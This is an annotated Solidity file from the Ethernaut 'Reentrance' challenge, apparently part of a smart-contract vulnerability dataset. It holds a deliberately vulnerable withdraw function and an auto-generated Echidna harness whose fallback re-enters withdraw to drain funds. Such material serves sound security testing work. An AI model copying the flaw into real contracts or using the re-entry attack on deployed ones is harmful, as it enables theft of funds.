/*
 * @source: https://ethernaut.zeppelin.solutions/level/0xf70706db003e94cfe4b5e27ffd891d5c81b39488
 * @author: Alejandro Santander
 * @vulnerable_at_lines: 24
 */

pragma solidity ^0.4.18;

contract Reentrance {

  mapping(address => uint) public balances;

  function donate(address _to) public payable {
    balances[_to] += msg.value;
  }

  function balanceOf(address _who) public view returns (uint balance) {
    return balances[_who];
  }

  function withdraw(uint _amount) public {
    if(balances[msg.sender] >= _amount) {
      // <yes> <report> REENTRANCY
      if(msg.sender.call.value(_amount)()) {
        _amount;
      }
      balances[msg.sender] -= _amount;
    }
  }

  function() public payable {}
}

// ===== AUTO-GENERATED ECHIDNA HARNESS (LLM) =====
contract EchidnaHarness {
    Reentrance public target;
    uint256 public deposited;
    uint256 public withdrawn;

    constructor() public payable {
        target = new Reentrance();
        target.donate.value(1 ether)(address(this));
        deposited = 1 ether;
    }

    function attack() public {
        target.withdraw(1 ether);
        assert(withdrawn <= deposited); // assertion fails => reentrancy CONFIRMED
    }

    function() public payable {
        withdrawn += msg.value;
        if (address(target).balance >= 1 ether) {
            target.withdraw(1 ether); // re-enter before balance is decremented
        }
    }
}
